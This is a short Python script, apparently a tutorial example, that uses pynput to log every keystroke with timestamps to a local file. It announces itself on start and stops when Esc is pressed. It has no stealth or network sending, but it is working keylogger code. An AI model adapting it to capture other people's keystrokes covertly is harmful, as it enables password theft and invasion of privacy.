from pynput import keyboard
import logging

# --- Configuration ---
LOG_FILE = "key_log.txt" # The file where keystrokes will be saved

# Set up the logging module to write to the specified file
# This is a simple way to handle file writing
logging.basicConfig(
    filename=LOG_FILE,
    level=logging.DEBUG,
    format='%(asctime)s: %(message)s'
)

def on_press(key):
    """
    This function is called every time a key is pressed.
    It logs the key press to the file.
    """
    try:
        # For alphanumeric keys, log the character directly
        logging.info(f'Alphanumeric key pressed: {key.char}')
    except AttributeError:
        # For special keys (like Shift, Ctrl, Enter, etc.), log the key name
        logging.info(f'Special key pressed: {key}')

def on_release(key):
    """
    This function is called every time a key is released.
    We can use this to stop the listener.
    """
    # In this example, we'll stop the listener when the 'Esc' key is pressed
    if key == keyboard.Key.esc:
        print("Exiting keylogger...")
        # Returning False stops the listener
        return False

# --- Main Execution ---
if __name__ == "__main__":
    print("Keylogger started. Press 'Esc' to stop.")
    
    # Create a listener that will call our functions on key press/release
    with keyboard.Listener(
            on_press=on_press,
            on_release=on_release) as listener:
        listener.join()

    print(f"Keylogger stopped. Log saved to {LOG_FILE}")
    
    